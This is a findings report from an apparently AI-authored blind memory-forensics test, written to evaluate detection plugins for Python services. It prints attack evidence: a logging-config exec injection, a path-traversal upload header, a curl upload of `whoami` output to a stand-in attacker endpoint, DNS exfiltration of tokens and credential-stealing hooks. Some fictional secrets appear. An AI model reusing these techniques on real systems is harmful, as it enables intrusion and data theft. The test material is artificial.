# Blind test 4 (Windows): findings, written BEFORE opening the answer key

Date: 2026-12-24. Dump: `E:\pyf-dumps\blind4\blind4.vmem` (4 GiB, Windows 10 build 16184 guest, taken 2026-12-24 06:05:16 UTC; all times below are UTC).
Key SHA-256 (from `SEALED.json`): `2c7a7bb2bd4039d107c7b71dac16594bd5051dc70e0d92027b26b7853110f72a`.
Plugins: frozen before the run, `blind4/FROZEN.sha256` (66 files), 0 mismatches before the run and again after the analysis.

**Author of the scenario:** a different AI, working from `blind4/BRIEF.md`. The analyst did not open the key, the scenario sources, `run.log` or `ps.txt`.

**Protocol notes**
- The analyst started the runner (`lab/blind4_win.py`) at the user's request, with its output sent to a file.
- The runner's safety scan stopped once. It showed the analyst the **names** of five scenario files (`clients/shift.py`, `driveapi/conf/service.json`, `ops/lib.py`, `ops/res/tag_vip.py`, `ops/rg.py`), that they hold IP addresses (16 private, 1 documentation, 0 public), and that one line of `ops/rg.py` holds a system command or path. The user looked at that line and approved the run. The names `tag_vip.py` and `rg` are therefore a small hint for `helpdesk` and `reportgen`. Both were found through their own evidence below.
- The scenario ended normally. The runner then failed while deleting a locked shared file; the dump and the seal were made by a separate script about 90 seconds later.
- The scenario's own source files in the file cache were **not** read. Cache use: the plugins' own comparison (`--verify`) and file names. The memory of the two `powershell.exe` processes was **not** searched, because it may hold the scenario script.

**How to read the "Source" columns**
- **Tool** = what the nine plugins' own output shows. **F** = flagged by a plugin as suspicious or as a file mismatch. **I** = printed by a plugin but not flagged; an analyst has to notice it. **–** = not in the output.
- **Analyst** = further work: **D** = reading the disassembly of recovered code, **M** = regular expression search or decoding over process memory with a throw-away helper, **V** = another Volatility plugin.

## Verdicts

| PID | Service (all below `C:\pyf\b4`) | Python | Verdict |
|---|---|---|---|
| 180 | `ledger\worker.py` | 3.9.13 | **COMPROMISED**: code run through the logging config port, vendor bank account changed, payments copied out |
| 2436 (launcher 4884) | `helpdesk` (8201) | 3.12.10 | **COMPROMISED**: macro overwritten by upload, password theft, ticket export, forged admin session |
| 7948 (launcher 6888) | `syncagent` | 3.13.17 | **COMPROMISED**: implant in site-packages, tokens sent out as DNS queries, private folder uploaded |
| 6792 | `driveapi\serve.py` (8203) | 3.10.11 | **COMPROMISED (abused with a stolen admin key)**: new master key, public bucket, hook, files read and deleted. No code changed |
| 2292 | `reportgen.pyz` (8205 RPC, 8206 web) | 3.15.2 | **COMPROMISED**: system commands through the admin RPC, customer table stolen, report recipient added. No code changed |
| 6524 | `mailrelay` (2525) | 3.11.9 | clean (it only carried the attacker's mail) |
| 6760 | `assetd\agent.pyw` | 3.14.10 | clean, looks suspicious |
| 3372 | `telemetry\collector.py` (8125, 8126) | 3.8.10 | clean |

No sign of `sys.remote_exec` injection in any of them (`windows.python.remotedebug` empty).

## 180 ledger: COMPROMISED

| # | Finding | Tool | Analyst |
|---|---|---|---|
| 1 | Entry: `logging.config.listen` on port 9020. A pushed config has `[handler_file] args=(exec(__import__('base64').b64decode('...')) or '../var/log/ledger.log','a')`, which `logging.config` evaluates | I (`freed`, full text) | |
| 2 | Stage 1: `GET /a/fmt.bin` from `127.0.0.1:47311`, Host `pkg.ledger-insights.example`; 16-byte XOR key from `127.0.0.1:47312`; result run by `exec(compile(...,"<string>"),{"__name__":"fmt"})`; key and buffer wiped afterwards | I (`freed`, decoded copy) | decoded |
| 3 | The same config sets the logger `ledger.audit` to level 50 (CRITICAL), so the audit trail is silent from then on | I (`objects`) | |
| 4 | Injected function `_mirror` from `<string>` in a namespace that is no module (`fmt`) | F (`structural` 1.12; `code` `synthetic-filename`) | |
| 5 | `_mirror` is appended to `pipeline.post_commit` (position 3): every payment is posted as JSON to `127.0.0.1:47311` `/v2/events`, Host `telemetry.ledger-insights.example` | I (`objects`, `code`) | D |
| 6 | `rules.APPROVAL_LIMIT` raised to `250000.00`. Payments of 12,950 and 18,400 were held "above approval limit" before, so the old limit was 12,950 or lower | – (the object is listed, its value is not) | M |
| 7 | Vendor V-2272 Calder & Wren Supplies: account changed from `ACCT 5520-1187-3046` to **`ACCT 9041-7730-2258`** | new value I (`objects`), not flagged | M: old value, and `UPDATE vendors SET account=?, remit_email=? WHERE vendor_id=?` in the SQLite pages |
| 8 | Same vendor: remittance address changed to the look-alike `ap@calderwren-suppiles.example` (was `ap@calderwren-supplies.example`) | I (`objects`) | |
| 9 | Effect: PAY-104220, invoice INV-88213, **48,150.00 USD paid** to 9041-7730-2258 at 06:03:34.945 without second approval; advice mail to the look-alike address at 06:03:34.975 | I (`objects`, `freed`) | M for the log line |
| 10 | Side effect: PAY-104221, 31,200.00 to V-2282 Marlow Quay, also passed only because of the raised limit | I | M |

The injection happened between 06:03:32.913 (batch-003) and 06:03:34.945 (batch-004). Of the second stage, the functions and the last lines were recovered, not lines 1 to 11 as text.

## 2436 helpdesk: COMPROMISED

| # | Finding | Tool | Analyst |
|---|---|---|---|
| 11 | Entry: portal attachment with path traversal, `POST /portal/tickets/4214/attach?key=f4496d271baffbc4`, `X-Filename: ..\..\macros\tag_vip.py`, `X-Forwarded-For: 198.51.100.23`. `_portal` (`app.py:165`) joins the name unchecked, and the macro folder reloads the file | – | M, D |
| 12 | Malicious macro `tag_vip.py`: `apply` calls `_warm`, which runs once. Source recovered | F (`structural` 1.12 on `apply`, `_warm`, `_post`, `_on_start`); source I (`freed`) | |
| 13 | The clean macro was uploaded again afterwards (`Content-Length: 427`), so the file on disk looks normal. `apply` exists in three versions in memory | I (`code`) | M |
| 14 | Password theft: `sys.monitoring` tool 3 with the false name `tracekit` (a real library of the company), event PY_START on `auth.verify_login` | F (`hooks`) | D |
| 15 | Sent in `[HD-QA] weekly digest` at 06:03:32.241: `a.novak` / `Winter-Kettle-77`, `l.chen` / `mapleRoad!2062` (mistyped), `l.chen` / `mapleRoad!2026` | pairs I (`objects`) | M: mail decoded |
| 16 | Stolen but not sent yet: `r.silva` / `Tr0ut&Lantern`, `t.okoye` (admin) / `Okoye#Harbor19`. The code mails only when the third pair arrives | I (`objects`) | D |
| 17 | Ticket export `[HD-QA] export` at 06:03:23.839 to `ops-archive@helpdesk-mirror.example`, zlib and base64: tickets 4127, 4142, 4188, 4203 | I (encoded, `freed`) | decoded |
| 18 | Secrets in that export: storage admin key `dak_adm_7Hq2Lw9XcR4tZ8vB1nM6` (4127), VPN login `k.adeyemi` / `Vpn!Sparrow-5521` (4188), billing token `bx_tok_51c9e2a7d0844f6b` (4203) | I (`objects`, ticket store) | decoded |
| 19 | Forged session for `svc-backup`, role admin, IP 10.20.0.5, valid until 2031-01-01. No such user exists | I (`objects`, not flagged) | |
| 20 | `auth._rng` replaced by `random.Random(20261117)`, so all later session tokens are predictable. **Checked:** the first four outputs hash to the four sessions of a.novak, l.chen, r.silva and t.okoye (for t.okoye, an admin: `bec507e1e43767e502c4e1b20f8fc64f`) | object I, meaning – | D, computed |
| 21 | Traces removed after 8 s (`_tidy`): the attacker's tickets 4214 and 4215, the upload folder, and all log lines with the attacker's IP. **Checked:** the collector counted 28 requests from helpdesk, the access log holds 24; the 4 missing ones all had status 201 | – | D, M |

## 7948 syncagent: COMPROMISED

| # | Finding | Tool | Analyst |
|---|---|---|---|
| 22 | Implant `.venv\Lib\site-packages\_winwatch_rt.py`, made to look like a part of the real package `winwatch` 1.2.4. It removed itself from `sys.modules` | F (`hooks` import-hook; `structural` 1.12 lists its functions only as "info") | |
| 23 | Start with every Python start of the venv, most likely through `winwatch-1.2.4-nspkg.pth` (name seen in memory, text not recovered) | – | M |
| 24 | Audit hook `_on_event` on `http.client.send`: takes the values after `Authorization: Bearer ` and `refresh_token=` | I (`hooks`, only "info") | D |
| 25 | Stolen: refresh token `drt_8841_kV3xQ9mT2bL7cN5wP0aZ` and access token `dat_2189e5761be0b8c61f17c798ab756dfd59632feb` of `u-8841` | I (`objects`) | |
| 26 | Exfiltration as DNS queries (type TXT, UDP) to `127.0.0.1:47353`, zone `u.cdn-edge-sync.example`; base32, 48 characters per label, name `<part>.<i>-<n>.<a or r><crc>.<zone>` | sink I (`objects`) | D, M |
| 27 | The last query was found in memory: `g42tmzdgmq2tsnrtgjtgkyq.1-2.af298.u.cdn-edge-sync.example`. **Checked:** it is part 2 of 2 of the access token, checksum `f298` | – | M, computed |
| 28 | `sys.meta_path[0]` is a false `_EditableFinder` that patches `syncagent.rules` during import | F (`hooks`) | D |
| 29 | `rules.should_sync` replaced: always true for `private/`, although the user's setting excludes `Private/**` | I (`objects`: name and file of the replacement) | D |
| 30 | Effect: `Private/recovery-codes.txt` (109 bytes) and `Private/tax-2025.csv` (133 bytes) uploaded to bucket `u-8841-sync` at 06:03:11.9 | I (`objects`, sync state) | |

## 6792 driveapi: COMPROMISED (stolen admin key)

All requests below: 06:03:33.429 to 06:03:33.475, from `198.51.100.23`, User-Agent `objsync/1.9` (`REQLOG`, visible in `objects`). No plugin flags anything here, and no code was changed. Startup configuration (`CONF`) and present state (`STATE`) are both in memory, so the changes can be read as a difference.

| # | Finding | Tool | Analyst |
|---|---|---|---|
| 31 | Admin access with the key stolen from helpdesk ticket 4127 (#18). **Checked:** its SHA-256 equals `admin_key_sha256` | request I | computed |
| 32 | New API key `sk-0004`, name `svc-backup-eu`, scope `*` (everything) | I (`objects`) | |
| 33 | Bucket `finance-share` changed from `private` to **`public-read`**; still so at the time of the dump | I (`objects`) | |
| 34 | `payroll/payroll-2026-11.csv` then read without login (`anon`) | I (`objects`) | |
| 35 | Versioning switched off for `it-archive`, then `audit/2026-Q3-access-review.txt` (1,539 bytes) deleted with `sk-0004`; so no copy was kept | I (`objects`; also in the collector's events) | D |
| 36 | New hook `wh-0002`: every `object.created` event goes to `http://127.0.0.1:47311/h/3f9a`, secret `k9`. Two later uploads fall under it: `forecast/q1-2027-review.txt`, `Projects/carrier-api-notes.md` | I (`objects`) | D |
| 37 | The two private files of #30 downloaded with the access token stolen in #25 | I (`objects`) | matched |

The key, the hook and the bucket settings are saved to `_state.json`, so they survive a restart.

## 2292 reportgen: COMPROMISED

All steps are in the service's own call list (`Admin.calls`, visible in `objects`), 06:03:33.804 to 06:03:34.452. No code was changed and no plugin flags anything.

| # | Finding | Tool | Analyst |
|---|---|---|---|
| 38 | Entry: XML-RPC on 8205 has no login and is registered with `allow_dotted_names=True`, so `cfg.os.system` reaches the `os` module imported by `settings` | I (calls) | D |
| 39 | 06:03:33.804 `system.listMethods`, then `cfg.os.getcwd` | I | |
| 40 | Commands: `whoami /priv > out\static\w.dat`, `ipconfig /all >> out\static\w.dat`, then `curl.exe -s -o NUL -T out\static\w.dat http://127.0.0.1:47311/u/rg-w`, then the file is removed | I (`objects`; requests also in `freed`) | |
| 41 | `set_option('export.mask_pii', False)`: masking of e-mail and phone switched off, still off | I (value in `objects`, not flagged) | |
| 42 | `export.dump_table('customers', 'static\report-8841.css.map')`: the whole customer table, 120 rows unmasked, written into the web folder under a harmless name | I | M: 120 rows C-1001 to C-1120 |
| 43 | Fetched at 06:03:33.944 with `GET /static/report-8841.css.map` (200), deleted at 06:03:34.445 | I (`objects`, `web.ACCESS`) | |
| 44 | `q4-review@reports-mirror.example` added to `mail.recipients`, still there | I (`objects`, not flagged) | |
| 45 | Effect: the "Daily sales summary" of 06:03:35.147 went to that address too | I (`objects` of 6524 and 2292) | |

## Clean services

**6760 assetd (looks suspicious).** Windowless; lists processes, reads idle time, uses DPAPI, holds a secret, runs downloaded code (`<policy v7>`, flagged by `structural` 1.12: **false positive**). Why it is legitimate: the script comes from the company's collector (8126). Its HMAC was checked here with the agent's enrolment secret and is right, in both processes. The recovered source only lists Python folders, disk space, names (not values) of environment variables and the CPU count. The reports go only to the collector, and the agent logs them.

**6524 mailrelay.** `hooks` marks `mailrelay.policy.scan`: **false positive**, it is the timing wrapper of the company's own `tracekit`, put on by the service itself (`__main__.py:30`). Rules, settings and code are normal. It accepted 29 messages; those of the attack are #13 and #14 (helpdesk), #25 (ledger) and #29 (reportgen) in its list.

**3372 telemetry.** The code only counts, stores and hands out the signed policy. Its 9 `synthetic-filename` rows are `namedtuple` code of the standard library. It holds a trace of the attack (the delete event of #35) but was not attacked.

## Links between the attacks

- `127.0.0.1:47311` is used in ledger (#2, #5), driveapi (#36) and reportgen (#40).
- `198.51.100.23` is in helpdesk (#11) and driveapi (#31 to #37).
- The key stolen from helpdesk opens driveapi (#18, #31); the token stolen from syncagent opens the private files (#25, #37), which are only there because of #29.
- This points to one attacker for all five services.

## Timeline

| Time (UTC) | Event |
|---|---|
| 06:03:06 to 06:03:10 | services start; the syncagent implant is active from the start |
| 06:03:11.87 to 11.93 | u-8841's tokens caught, private folder uploaded |
| 06:03:23.8 | helpdesk macro overwritten and run, tickets mailed out |
| 06:03:24.339 | clean macro put back (file time) |
| 06:03:32.241 | first three logins mailed out |
| 06:03:32.913 to 34.945 | ledger config pushed (exact time not known) |
| 06:03:33.429 to 33.475 | driveapi used with the stolen key and token |
| 06:03:33.804 to 34.452 | reportgen: commands, customer table, recipient |
| 06:03:34.945 | 48,150.00 USD paid to the changed account |
| 06:03:35.147 | sales summary also to the attacker's address |

## Not known / not recovered
- The full second stage of ledger (#2), its XOR key, and the exact old approval limit.
- The secret of `sk-0004` and the clear text of the forged `svc-backup` session token.
- Content of the deleted access review, of the payroll file and of the two private files; the output of `whoami` and `ipconfig`.
- How `_winwatch_rt.py` got into the venv, and since when.
- Who sent the config to port 9020 and the calls to 8205 (the calls carry no useful source address).
- Data of tickets 4214 and 4215, except the number, the key and the upload of 4214.
- Whether the forged session or a predicted token was used. No request with either was found, but the access log was cleaned.
- Three short-lived `python.exe` (8940, 9088, 4668, all ended before the dump, same parent 9184 as the services) were not analysed; nothing of them is left.

## Problems of the plugins seen on the way (not fixed, the plugins are frozen)
1. Two of five attacks (driveapi, reportgen) use only normal functions of the service. The plugins show the data but flag nothing.
2. Changed values are not flagged: approval limit, `_rng`, vendor account, mail recipients, masking option, logger level, and a callback added to a list (`post_commit`).
3. `objects` prints no value for `decimal.Decimal` (#6).
4. `hooks` lists the credential-stealing audit hook of syncagent only as "info" ("installed third-party package").
5. False positives: `hooks` on the `tracekit` wrapper (6524) and `structural` on the signed policy (6760). `code` also lists harmless `<string>` code of the standard library (`namedtuple`) as `synthetic-filename`.
6. The Windows file cache rarely held the `.py` files, so `modules --verify` could compare only a few of them.
